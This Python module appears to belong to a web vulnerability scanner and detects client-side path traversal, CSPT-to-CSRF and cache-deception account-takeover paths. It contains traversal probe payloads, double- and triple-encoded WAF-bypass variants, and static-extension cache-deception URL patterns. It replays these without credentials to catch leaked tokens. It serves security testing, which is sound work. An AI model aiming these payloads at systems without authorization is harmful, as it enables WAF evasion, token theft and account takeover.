"""Client-Side Path Traversal (CSPT / OSRF), CSPT2CSRF & Cache Deception ATO detector.

Grounded in HackTricks Client-Side Path Traversal research, Doyensec CSPT2CSRF,
and Zere's "Cache Deception + CSPT: Turning Non Impactful Findings into ATO":
  - `dom_static`: audits `recon/js_analysis.json` (`cspt_sinks`) for unencoded
    `fetch`/`axios`/`XHR`/router path concatenation paired with DOM/route/upload
    taint sources and custom JS auth headers (`Authorization`/`X-Auth-Token`).
  - `passive`: correlates captured flows where an HTML/Referer query parameter
    value flows verbatim into a same-session authenticated API path segment or
    carries `../`/`..%2f` traversal sequences into static/API routes.
  - `active` (scope-gated & non-destructive):
      1. Probes query parameters against negative controls for unencoded dot-dot
         (`../ar7k9z_cspt`, `..;/ar7k9z_cspt`) landing inside client fetch/XHR/
         attribute/hydration URL sinks (`cspt_active_unencoded_path_sink`).
      2. Tests authenticated API/JS-discovered endpoints using traversal + static
         extension cache deception paths (`..%2ftoken.css`, `/static/..%2f...`,
         `;ar7k9z.css`, `.css`) under full custom/standard auth headers, then
         verifies unauthenticated replay (`cspt_cache_deception_ato`, CRITICAL)
         strictly against SPA soft-404 negative controls.
"""
from __future__ import annotations

import json
import os
import re
from typing import Any
from urllib.parse import parse_qsl, unquote, urlparse, urlunparse

from checks.base import CheckInput
from checks.common import (
    build_evidence,
    cache_busted_url,
    clean_req_headers,
    collect_flows,
    hdr_map,
    make_finding,
    responses_near_identical,
)
from core.http import SafeClient
from core.models import Confidence, Finding, Severity
from engine.diff import _is_error_body, response_markers

_CUSTOM_AUTH_HDRS = frozenset({
    "x-auth-token", "x-api-key", "x-access-token", "x-session-token",
    "x-csrf-token", "x-xsrf-token", "api-key", "token",
})
_CSPT_PARAM_RE = re.compile(
    r"(?i)^(?:id|user|username|slug|doc|file|path|view|tab|report|endpoint|target|resource|profile|item|page)$"
)
_AUTH_TOKEN_EP_RE = re.compile(
    r"(?i)(/me|/profile|/account|/user|/token|/session|/auth|/key|/secret|/whoami|/settings|/api/)"
)
_TOKEN_LEAK_RE = re.compile(
    r'(?i)"(?:access_token|refresh_token|id_token|token|api_key|apiKey|secret|session|session_id|jwt|email)"\s*:\s*"([^"]{4,})"'
)
_CLIENT_SINK_CTX_RE = re.compile(
    r"(?is)(?:fetch\s*\(|axios(?:\.\w+)?\s*\(|(?:this\.)?http\.\w+\s*\(|xhr\.open\s*\(|hx-(?:get|post|put|delete)\s*=|"
    r"data-(?:url|api|endpoint|src|path)\s*=|(?:src|href|action)\s*=\s*['\"]?|"
    r'"(?:apiUrl|endpoint|resourceUrl|fetchUrl)"\s*:|window\.location\s*=)[^\n\r<]{0,180}'
)
_CSPT_REF_TRAV_RE = re.compile(r"(?i)(?:\.\./|\.\.%2f|\.\.%252f|\.\.;/)")
_STATIC_EXT_RE = re.compile(r"(?i)\.(?:css|js|png|jpe?g|gif|webp|woff2?|ico|map|svg)$")
_CSPT_ACTIVE_PROBES: tuple[tuple[str, str, tuple[str, ...]], ...] = (
    ("dotdot_slash", "../ar7k9z_cspt", ("../ar7k9z_cspt",)),
    ("encoded_dotdot", "..%2far7k9z_cspt", ("../ar7k9z_cspt",)),
    ("semicolon_dotdot", "..;/ar7k9z_cspt", ("..;/ar7k9z_cspt",)),
    ("query_suffix_truncation", "../ar7k9z_cspt?ar=1", ("../ar7k9z_cspt?ar=1",)),
    ("hash_suffix_truncation", "../ar7k9z_cspt#ar", ("../ar7k9z_cspt#ar",)),
)
# Matan Berson Encoding-Level WAF vs App Bypasses:
# (mode, raw_payload, accepted_tokens, require_client_decode_hint, rationale)
_CSPT_WAF_LEVEL_PROBES: tuple[tuple[str, str, tuple[str, ...], bool, str], ...] = (
    (
        "waf_eq_app_dot_encode",
        "%252e%252e%2far7k9z_cspt",
        ("%2e%2e/ar7k9z_cspt", "../ar7k9z_cspt"),
        False,
        "WAF == App (Level 1): double-encoded dot `%252e` bypasses `..` inspection and decodes to browser-normalized `%2e%2e/`.",
    ),
    (
        "waf_lt_app_double_encode",
        "..%252far7k9z_cspt",
        ("../ar7k9z_cspt", "..%2far7k9z_cspt"),
        True,
        "WAF < App (Level 1 vs 2): double-encoded slash evades WAF and decodes into traversal inside client `decodeURIComponent()`/`fetch`.",
    ),
    (
        "waf_lt_app_full_double",
        "%252e%252e%252far7k9z_cspt",
        ("../ar7k9z_cspt", "%2e%2e/ar7k9z_cspt", "..%2far7k9z_cspt"),
        True,
        "WAF < App (Level 1 vs 2): full double-encoded traversal evades WAF and resolves inside secondary client decode.",
    ),
    (
        "waf_gt_app_depth_padding",
        "a%252fa/../../ar7k9z_cspt",
        ("a%2fa/../../ar7k9z_cspt", "../ar7k9z_cspt"),
        False,
        "WAF > App (Level 2 vs 1): `a%252fa/../../` evaluates to depth 0 (`a/a/../..`) at Level-2 WAF but depth -1 (`a%2fa/../..`) at Level-1 App.",
    ),
    (
        "waf_level3_triple_encode",
        "%25252e%25252e%25252far7k9z_cspt",
        ("%2e%2e/ar7k9z_cspt", "../ar7k9z_cspt"),
        True,
        "Level-3 multi-decoding discrepancy (`%25252e%25252e%25252f`) survived multi-layer WAF normalization.",
    ),
)
_DECODE_HINT_RE = re.compile(r"(?i)(?:decodeURIComponent|decodeURI|unescape)\s*\(")


def _cspt_finding(
    ci: CheckInput,
    *,
    fid: str,
    title: str,
    severity: str,
    confidence: str,
    endpoint: str,
    classification: str,
    methodology: str,
    param: str = "",
    remediation: str = "",
    extra: dict[str, Any] | None = None,
    poc: str = "",
    notes: str = "",
) -> Finding:
    ev = build_evidence(
        classification=classification,
        methodology=methodology,
        target=endpoint,
        param=param,
        remediation=remediation or (
            "Sanitize path parameters strictly with `encodeURIComponent()` / path-segment regex allowlists "
            "before passing values into `fetch()`, `axios`, `XHR`, or router paths, enforce CSRF tokens on "
            "state-changing routes, and set `Cache-Control: no-store, private` + disable extension-based CDN caching."
        ),
        extra=extra,
    )
    return make_finding(
        ci.signature,
        fid=fid,
        title=title,
        category="cspt",
        severity=severity,
        confidence=confidence,
        endpoint=endpoint,
        default_ref="OWASP WSTG-ATHZ-01 / CWE-22 / CWE-352",
        evidence=ev,
        poc=poc,
        notes=notes,
    )


def _load_js_analysis(ci: CheckInput) -> dict[str, Any]:
    path = os.path.join(ci.ctx.run_dir, "js_analysis.json")
    if not os.path.isfile(path):
        return {}
    try:
        with open(path) as fh:
            return json.load(fh) or {}
    except Exception:
        return {}


def _has_any_auth(req_headers: dict[str, str] | None) -> bool:
    rh = hdr_map(req_headers)
    return bool(rh.get("authorization") or rh.get("cookie") or any(k in rh for k in _CUSTOM_AUTH_HDRS))


def run_dom_static(ci: CheckInput) -> list[Finding]:
    """Inspect JS/SourceMap extracted `cspt_sinks` without sending any HTTP requests."""
    out: list[Finding] = []
    analysis = _load_js_analysis(ci)
    if not analysis:
        return out

    seen: set[tuple[str, str, str]] = set()
    for item in analysis.get("cspt_sinks", []) or []:
        url = str(item.get("file", ""))
        ep = urlparse(url).path or url
        sink = str(item.get("sink", "fetch"))
        method = str(item.get("method", "GET")).upper()
        tmpl = str(item.get("path_template", ""))
        sources = list(item.get("sources") or [])
        has_custom_auth = bool(item.get("attaches_auth_headers"))
        is_upload = bool(item.get("upload_gadget"))
        has_suffix = bool(item.get("has_trailing_suffix"))
        kind = str(item.get("cspt_kind") or ("cspt2csrf_candidate" if method in ("POST", "PUT", "PATCH", "DELETE") else "cspt_info_or_cache_candidate"))

        k = (ep, method, tmpl)
        if k in seen:
            continue
        seen.add(k)

        if kind == "cspt2csrf_candidate":
            sev = Severity.HIGH.value if (sources or is_upload) else Severity.MEDIUM.value
            conf = Confidence.HIGH.value if (sources and is_upload) else Confidence.MEDIUM.value
            fid = "cspt_js_cspt2csrf_sink"
            prefix = "Upload-to-CSPT2CSRF" if is_upload else "CSPT2CSRF"
            title = f"{prefix} {method} sink `{sink}` (`{tmpl[:60]}`) in {ep}"
            cls = "Client-Side Path Traversal -> On-Site CSRF (CSPT2CSRF)"
            note = (
                "State-changing client request constructs its path without `encodeURIComponent`, bypassing `SameSite` cookies "
                "and auto-attached anti-CSRF headers (`X-Xsrf-Token`/`Authorization`); use `?ar=`/`#` to truncate trailing path suffixes if present."
            )
        else:
            sev = Severity.HIGH.value if (sources and has_custom_auth) else (Severity.MEDIUM.value if (sources or has_custom_auth) else Severity.LOW.value)
            conf = Confidence.MEDIUM.value if sources else Confidence.LOW.value
            fid = "cspt_js_fetch_cache_or_info_sink"
            title = f"CSPT {method} path sink `{sink}`{' (+ auth headers)' if has_custom_auth else ''} in {ep}"
            cls = "Client-Side Path Traversal Sink (Info / Cache Deception Candidate)"
            note = (
                "Authenticated client request builds dynamic URL path without `encodeURIComponent`; if combined with a URL/extension cache discrepancy, leaked tokens become cache-harvestable."
                if has_custom_auth
                else "Dynamic URL path construction in client JS may allow traversing to unintended same-origin API routes."
            )

        out.append(_cspt_finding(
            ci,
            fid=fid,
            title=title,
            severity=sev,
            confidence=conf,
            endpoint=ep,
            param=", ".join(sources) if sources else tmpl[:60],
            classification=cls,
            methodology="static_js_cspt_source_to_path_sink",
            extra={
                "file": url,
                "sink": sink,
                "method": method,
                "path_template": tmpl,
                "sources": sources,
                "cspt_kind": kind,
                "attaches_auth_headers": has_custom_auth,
                "upload_gadget": is_upload,
                "has_trailing_suffix": has_suffix,
                "snippet": item.get("snippet", ""),
            },
            notes=note,
        ))
    return out


def run_passive(ci: CheckInput) -> list[Finding]:
    """Correlate captured flows for live CSPT source->API path taint and traversal traces."""
    out: list[Finding] = []
    seen_taint: set[tuple[str, str]] = set()
    seen_trav: set[str] = set()
    flows = collect_flows(ci)

    # Collect HTML / navigation query parameters for two-hop referrer/session correlation
    ref_param_vals: list[tuple[str, str, str]] = []
    for fr in flows:
        p = urlparse(fr.url or "")
        for k, v in parse_qsl(p.query, keep_blank_values=True):
            uv = unquote(v or "").strip("/")
            if len(uv) >= 4 and re.fullmatch(r"[A-Za-z0-9_.-]{4,48}", uv):
                ref_param_vals.append((p.path or "/", k, uv))

    for fr in flows:
        p = urlparse(fr.url or "")
        ep = p.path or (fr.path or "").split("?", 1)[0]
        if _STATIC_EXT_RE.search(ep) and not _CSPT_REF_TRAV_RE.search(ep):
            continue
        rh = hdr_map(fr.req_headers)
        referer = rh.get("referer", "")

        # 1) Explicit traversal tokens observed in Referer or URL pointing into same-origin API routes
        if ep not in seen_trav and _has_any_auth(fr.req_headers):
            if _CSPT_REF_TRAV_RE.search(referer) or _CSPT_REF_TRAV_RE.search(fr.url or ""):
                seen_trav.add(ep)
                out.append(_cspt_finding(
                    ci,
                    fid="cspt_passive_traversal_redirect_trace",
                    title=f"Passive CSPT traversal trace targeting authenticated route {ep}",
                    severity=Severity.HIGH.value,
                    confidence=Confidence.HIGH.value,
                    endpoint=ep,
                    classification="Observed Client Traversal Request in Proxy History",
                    methodology="passive_cspt_referer_or_url_traversal_audit",
                    extra={"referer": referer[:160], "method": fr.method, "status": fr.status},
                    notes="Authenticated browser request followed dot-segment traversal syntax from Referer/query context.",
                ))

        # 2) Two-hop parameter-to-API-path interpolation (Doyensec CSPT Canary style)
        if not _has_any_auth(fr.req_headers):
            continue
        segs = [s for s in (ep or "").split("/") if s]
        sources_to_check: list[tuple[str, str, str]] = []
        if referer:
            rp = urlparse(referer)
            for rk, rv in parse_qsl(rp.query, keep_blank_values=True):
                urv = unquote(rv or "").strip("/")
                if len(urv) >= 4:
                    sources_to_check.append((rp.path or "/", rk, urv))
        sources_to_check.extend(ref_param_vals)

        for src_path, param_k, param_v in sources_to_check:
            if src_path == ep or (ep, param_k) in seen_taint:
                continue
            if param_v in segs:
                seen_taint.add((ep, param_k))
                out.append(_cspt_finding(
                    ci,
                    fid="cspt_passive_flow_taint",
                    title=f"CSPT parameter-to-API path link: `{param_k}` ({src_path}) -> `{ep}`",
                    severity=Severity.HIGH.value if fr.method.upper() != "GET" else Severity.MEDIUM.value,
                    confidence=Confidence.MEDIUM.value,
                    endpoint=ep,
                    param=param_k,
                    classification="Client-Side Parameter-to-Path Interpolation",
                    methodology="passive_cspt_two_hop_flow_correlation",
                    extra={
                        "source_page": src_path,
                        "param": param_k,
                        "interpolated_value": param_v,
                        "api_method": fr.method.upper(),
                        "status": fr.status,
                    },
                    notes="Value from frontend page query parameter appears verbatim as a path segment in a subsequent credentialed API request.",
                ))
                break
    return out


def _eval_cspt_sink_probes(
    ci: CheckInput,
    client: SafeClient,
    *,
    ep: str,
    param: str,
    surface: str,
    ctrl_url: str,
    build_probe_url,
    hdrs: dict[str, str],
    base_text: str,
) -> list[Finding]:
    """Run direct CSPT + Erasec suffix truncation + Matan Berson WAF encoding-level bypasses."""
    try:
        r_ctrl = client.get(ctrl_url, headers=hdrs, reason=f"cspt:ctrl:{param}")
    except Exception:
        r_ctrl = None
    ctrl_text = (r_ctrl.text or "") if r_ctrl is not None else base_text
    if "ar7k9z_cspt" in ctrl_text:
        return []
    ctrl_status = getattr(r_ctrl, "status_code", None)
    waf_blocked = False

    for mode, raw_pay, expected_list in _CSPT_ACTIVE_PROBES:
        mut_url = build_probe_url(raw_pay)
        try:
            r_mut = client.get(mut_url, headers=hdrs, reason=f"cspt:{mode}:{param}")
        except Exception:
            continue
        if r_mut is None or r_mut.status_code >= 500:
            continue
        if r_mut.status_code in (403, 406, 429):
            waf_blocked = True
            continue
        mtext = r_mut.text or ""
        for exp_tok in expected_list:
            pos = mtext.find(exp_tok)
            if pos == -1:
                continue
            window = mtext[max(0, pos - 160): min(len(mtext), pos + 80)]
            if _CLIENT_SINK_CTX_RE.search(window):
                return [_cspt_finding(
                    ci,
                    fid="cspt_active_unencoded_path_sink",
                    title=f"Unencoded CSPT traversal `{exp_tok}` ({surface}) into client URL sink via `{param}` at {ep}",
                    severity=Severity.HIGH.value,
                    confidence=Confidence.HIGH.value,
                    endpoint=ep,
                    param=param,
                    classification="Confirmed Unencoded Client-Side Path Sink",
                    methodology=f"active_cspt_{surface}_probe_{mode}",
                    extra={
                        "param": param,
                        "surface": surface,
                        "variant": mode,
                        "probe_url": mut_url,
                        "context_snippet": window.strip()[:180],
                        "ctrl_status": ctrl_status,
                        "status": r_mut.status_code,
                    },
                    poc=mut_url,
                    notes="Dot-segment/delimiter payload survived cleanly unencoded inside client fetch/XHR/attribute URL construction.",
                )]

    # Matan Berson Encoding-Level WAF vs App Bypass Probing
    for mode, raw_pay, expected_list, req_decode, rationale in _CSPT_WAF_LEVEL_PROBES:
        mut_url = build_probe_url(raw_pay)
        try:
            r_mut = client.get(mut_url, headers=hdrs, reason=f"cspt:waf_{mode}:{param}")
        except Exception:
            continue
        if r_mut is None or r_mut.status_code >= 500 or r_mut.status_code in (403, 406, 429):
            continue
        mtext = r_mut.text or ""
        for exp_tok in expected_list:
            pos = mtext.find(exp_tok)
            if pos == -1:
                continue
            window = mtext[max(0, pos - 180): min(len(mtext), pos + 100)]
            if not _CLIENT_SINK_CTX_RE.search(window):
                continue
            if req_decode and exp_tok in ("..%2far7k9z_cspt", "%2e%2e%2far7k9z_cspt") and not _DECODE_HINT_RE.search(window):
                continue
            return [_cspt_finding(
                ci,
                fid="cspt_waf_encoding_level_bypass",
                title=f"CSPT WAF encoding-level bypass (`{mode}`, {surface}) into client sink via `{param}` at {ep}",
                severity=Severity.HIGH.value,
                confidence=Confidence.HIGH.value,
                endpoint=ep,
                param=param,
                classification="WAF-Bypass Client-Side Path Traversal (Encoding-Level Mismatch)",
                methodology=f"active_cspt_waf_level_{mode}_{surface}",
                extra={
                    "param": param,
                    "surface": surface,
                    "variant": mode,
                    "waf_bypass_mode": mode,
                    "waf_blocked_direct": waf_blocked,
                    "probe_url": mut_url,
                    "context_snippet": window.strip()[:180],
                    "ctrl_status": ctrl_status,
                    "status": r_mut.status_code,
                },
                poc=mut_url,
                notes=rationale,
            )]
    return []


def _probe_unencoded_client_path_sink(ci: CheckInput, client: SafeClient, fr) -> list[Finding]:
    """Check query params & SPA URL paths for unencoded CSPT and Matan Berson WAF-level bypasses."""
    p = urlparse(fr.url or "")
    ep = p.path or "/"
    hdrs = clean_req_headers(fr.req_headers)
    body_base = fr.resp_body or ""
    params = parse_qsl(p.query, keep_blank_values=True)

    if params:
        ordered = sorted(range(len(params)), key=lambda i: 0 if _CSPT_PARAM_RE.match(params[i][0]) else 1)
        for idx in ordered[:3]:
            k, _orig_v = params[idx]
            ctrl_qs = [(pk, "ar7k9z_ctrl" if i == idx else pv) for i, (pk, pv) in enumerate(params)]
            ctrl_url = urlunparse(p._replace(query="&".join(f"{pk}={pv}" for pk, pv in ctrl_qs)))

            def _q_builder(raw_pay: str, _idx: int = idx, _params=params, _p=p) -> str:
                mut_qs = [(pk, raw_pay if i == _idx else pv) for i, (pk, pv) in enumerate(_params)]
                return urlunparse(_p._replace(query="&".join(f"{pk}={pv}" for pk, pv in mut_qs)))

            hits = _eval_cspt_sink_probes(
                ci, client,
                ep=ep, param=k, surface="query",
                ctrl_url=ctrl_url, build_probe_url=_q_builder,
                hdrs=hdrs, base_text=body_base,
            )
            if hits:
                return hits

    # SPA path-segment CSPT route probing (e.g. `/viewpost/<slug>`) when baseline page has a client sink
    if fr.status == 200 and _CLIENT_SINK_CTX_RE.search(body_base):
        clean_ep = ep.rstrip("/") or ""
        path_prefixes = [clean_ep] if clean_ep else []
        if clean_ep.count("/") >= 2:
            parent_ep = clean_ep.rsplit("/", 1)[0]
            if parent_ep and parent_ep not in path_prefixes:
                path_prefixes.append(parent_ep)
        for pfx in path_prefixes:
            ctrl_p = urlunparse(p._replace(path=f"{pfx}/ar7k9z_ctrl", query=""))
            hits_p = _eval_cspt_sink_probes(
                ci, client,
                ep=ep, param="url_path", surface="path",
                ctrl_url=ctrl_p,
                build_probe_url=lambda rp, _ce=pfx, _p=p: urlunparse(_p._replace(path=f"{_ce}/{rp}", query="")),
                hdrs=hdrs, base_text=body_base,
            )
            if hits_p:
                return hits_p
    return []


def _probe_cspt_cache_deception_ato(
    ci: CheckInput,
    client: SafeClient,
    fr,
    markers_a: list[str],
    seen_wcd: set[str],
) -> list[Finding]:
    """Verify Zere-style Cache Deception + CSPT ATO across custom/standard auth headers."""
    p = urlparse(fr.url or "")
    ep = p.path or "/"
    if ep in seen_wcd or _STATIC_EXT_RE.search(ep):
        return []
    seen_wcd.add(ep)

    auth_hdrs = clean_req_headers(fr.req_headers)
    unauth_hdrs = clean_req_headers(fr.req_headers, strip_auth=True, extra_drop=_CUSTOM_AUTH_HDRS)

    ep_clean = ep.rstrip("/") or "/"
    trimmed = ep.lstrip("/")
    segs = [s for s in ep_clean.split("/") if s]
    leaf = segs[-1] if segs else "me"
    parent_prefix = "/" + "/".join(segs[:-1]) if len(segs) > 1 else ""

    candidates: list[tuple[str, str]] = []
    if parent_prefix:
        candidates.append(("cspt_sibling_traversal_css", f"{parent_prefix}/users/..%2f{leaf}.css"))
        candidates.append(("cspt_parent_traversal_css", f"{parent_prefix}/..%2f{leaf}.css"))
        candidates.append(("cspt_waf_level_dot_css", f"{parent_prefix}/%252e%252e%2f{leaf}.css"))
        candidates.append(("cspt_waf_level_padding_css", f"{parent_prefix}/a%252fa/../../{leaf}.css"))
    candidates.extend([
        ("cspt_assets_prefix_norm", f"/assets/..%2f{trimmed}.css"),
        ("cspt_static_prefix_norm", f"/static/..%2f{trimmed}.css"),
        ("cspt_suffix_css", f"{ep_clean}.css"),
        ("cspt_segment_css", f"{ep_clean}/ar7k9z_cspt.css"),
        ("cspt_semicolon_css", f"{ep_clean};ar7k9z.css"),
    ])

    # Record unauthenticated clean baseline of original URL (WITH query params!) + check it isn't already public
    try:
        r_unauth_base = client.get(fr.url, headers=unauth_hdrs, reason="cspt_wcd:unauth_orig")
    except Exception:
        r_unauth_base = None
    ctrl_resp = None

    for vname, vpath in candidates:
        test_url = cache_busted_url(urlunparse(p._replace(path=vpath)))
        try:
            r_auth = client.get(test_url, headers=auth_hdrs, reason=f"cspt_wcd:auth:{vname}")
        except Exception:
            continue
        if r_auth is None or r_auth.status_code != 200 or _is_error_body(r_auth.text or ""):
            continue

        # If the original URL itself serves the identical response unauthenticated, no auth boundary is bypassed!
        if r_unauth_base is not None and r_unauth_base.status_code == 200 and responses_near_identical(r_auth, r_unauth_base):
            continue

        auth_body = r_auth.text or ""
        a_hits = response_markers(auth_body, markers_a) if markers_a else []
        tok_hits = _TOKEN_LEAK_RE.findall(auth_body)
        if not a_hits and not tok_hits and (r_unauth_base is None or r_unauth_base.status_code not in (401, 403)):
            continue

        try:
            r_unauth = client.get(test_url, headers=unauth_hdrs, reason=f"cspt_wcd:unauth:{vname}")
        except Exception:
            continue
        if r_unauth is None or r_unauth.status_code != 200 or _is_error_body(r_unauth.text or ""):
            continue

        unauth_body = r_unauth.text or ""
        u_hits = response_markers(unauth_body, markers_a) if markers_a else []
        u_toks = _TOKEN_LEAK_RE.findall(unauth_body)
        same_body = bool(u_hits or u_toks) or responses_near_identical(r_auth, r_unauth)
        if not same_body:
            continue

        # Ensure unauthenticated response differs from original unauth baseline and soft-404 catch-all
        if r_unauth_base is not None and r_unauth_base.status_code == 200 and responses_near_identical(r_unauth, r_unauth_base):
            continue
        unauth_rh = hdr_map(r_unauth.headers)
        cache_hit = any(k in unauth_rh.get(h, "").lower() for h in ("x-cache", "cf-cache-status", "cache-status") for k in ("hit",))
        if not u_hits and not u_toks and not cache_hit:
            if ctrl_resp is None:
                ctrl_u = cache_busted_url(urlunparse(p._replace(path="/__ar_cspt_wcd_ctrl_9x__.css")))
                try:
                    ctrl_resp = client.get(ctrl_u, headers=unauth_hdrs, reason="cspt_wcd:neg_ctrl")
                except Exception:
                    ctrl_resp = None
            if responses_near_identical(r_unauth, ctrl_resp):
                continue

        auth_hdr_names = [hk for hk in hdr_map(fr.req_headers) if hk == "authorization" or hk in _CUSTOM_AUTH_HDRS]
        return [_cspt_finding(
            ci,
            fid="cspt_cache_deception_ato",
            title=f"Cache Deception + CSPT ATO path (`{vname}`) exposes authenticated data/token unauthenticated at {ep}",
            severity=Severity.CRITICAL.value,
            confidence=Confidence.HIGH.value,
            endpoint=ep,
            param=vpath,
            classification="Cache Deception + CSPT Account Takeover Primitive",
            methodology=f"active_cspt_cache_deception_{vname}",
            extra={
                "variant": vname,
                "url": test_url,
                "deception_path": vpath,
                "leaked_markers": u_hits or [t[:12] + "..." for t in u_toks[:3]],
                "custom_auth_headers_used": auth_hdr_names,
                "cache_hit": cache_hit,
                "ctrl_status": getattr(ctrl_resp, "status_code", getattr(r_unauth_base, "status_code", None)),
                "status": r_unauth.status_code,
            },
            poc=test_url,
            notes=(
                "Authenticated API route (including JS custom auth headers like `X-Auth-Token`/`Authorization`) "
                "returned cacheable sensitive payload via traversal/static-extension path readable unauthenticated."
            ),
        )]
    return []


def run_active(ci: CheckInput) -> list[Finding]:
    """Verify unencoded CSPT dot-segment client path sinks and Zere Cache Deception ATO paths."""
    out: list[Finding] = []
    seen_sink_eps: set[str] = set()
    seen_wcd_eps: set[str] = set()
    ident_a = ci.identities.get("A")
    markers_a = [
        str(m) for m in ([ident_a.email, ident_a.user_id] + list(ident_a.emails))
        if m and len(str(m)) >= 4
    ] if ident_a else []

    client = SafeClient(ci.ctx)
    try:
        flows = list(collect_flows(ci, include_recon=True))
        # Prioritize sensitive token/profile/auth flows first for Zere Cache Deception testing
        flows.sort(key=lambda fr: 0 if _AUTH_TOKEN_EP_RE.search(fr.path or "") else 1)

        for fr in flows:
            if (fr.method or "GET").upper() != "GET":
                continue
            p = urlparse(fr.url or "")
            ep = p.path or (fr.path or "").split("?", 1)[0]
            if ("?" in (fr.url or "") or _CLIENT_SINK_CTX_RE.search(fr.resp_body or "")) and ep not in seen_sink_eps and len(seen_sink_eps) < 8:
                seen_sink_eps.add(ep)
                out.extend(_probe_unencoded_client_path_sink(ci, client, fr))

            if fr.status == 200 and _has_any_auth(fr.req_headers) and len(seen_wcd_eps) < 8:
                out.extend(_probe_cspt_cache_deception_ato(ci, client, fr, markers_a, seen_wcd_eps))

        verify_browser = bool(
            ci.signature.get("verify_browser")
            or ci.ctx.settings.get("agent", {}).get("browser_verify", False)
        )
        if verify_browser:
            try:
                from agent.browser import BrowserVerify

                bv = BrowserVerify(ci.ctx)
                if bv.available():
                    try:
                        checked_bv: set[str] = set()
                        for fr in flows:
                            if (fr.method or "GET").upper() != "GET" or fr.status != 200:
                                continue
                            ct = hdr_map(fr.resp_headers).get("content-type", "").lower()
                            if ct and "html" not in ct:
                                continue
                            p = urlparse(fr.url or "")
                            ep = p.path or "/"
                            if ep in checked_bv or _STATIC_EXT_RE.search(ep):
                                continue
                            checked_bv.add(ep)
                            params = parse_qsl(p.query, keep_blank_values=True)
                            ordered = sorted(params, key=lambda kv: 0 if _CSPT_PARAM_RE.match(kv[0]) else 1)
                            probe_res = None
                            if ordered:
                                probe_res = bv.verify_cspt(
                                    fr.url, param=ordered[0][0], canary="ar7k9z_cspt",
                                    headers=clean_req_headers(fr.req_headers),
                                )
                            if not (probe_res and probe_res.get("cspt_triggered")):
                                probe_res = bv.verify_cspt(
                                    fr.url, fragment_probe="../ar7k9z_cspt", canary="ar7k9z_cspt",
                                    headers=clean_req_headers(fr.req_headers),
                                )
                            if probe_res and probe_res.get("cspt_triggered"):
                                matched = probe_res.get("matched_requests") or []
                                out.append(_cspt_finding(
                                    ci,
                                    fid="cspt_browser_request_confirmed",
                                    title=f"Live browser CSPT confirmed: client bundle issued traversed fetch/XHR at {ep}",
                                    severity=Severity.HIGH.value,
                                    confidence=Confidence.HIGH.value,
                                    endpoint=ep,
                                    param=ordered[0][0] if ordered else "fragment",
                                    classification="Runtime Browser-Confirmed Client-Side Path Traversal",
                                    methodology="active_playwright_cspt_request_interception",
                                    extra={
                                        "probe_url": probe_res.get("target_url", fr.url),
                                        "matched_requests": matched[:5],
                                        "browser_confirmed": True,
                                        "browser_verification": probe_res.get("classification"),
                                        "status": 200,
                                    },
                                    poc=str(probe_res.get("target_url", fr.url)),
                                    notes="Playwright request listener observed live fetch/XHR resolution containing traversal canary.",
                                ))
                            if len(checked_bv) >= 3:
                                break
                    finally:
                        bv.close()
            except Exception:
                pass
    finally:
        client.close()
    return out


def run(ci: CheckInput) -> list[Finding]:
    fn = ci.signature.get("detector_fn")
    if fn == "dom_static":
        return run_dom_static(ci)
    if fn == "active":
        return run_active(ci)
    return run_passive(ci)
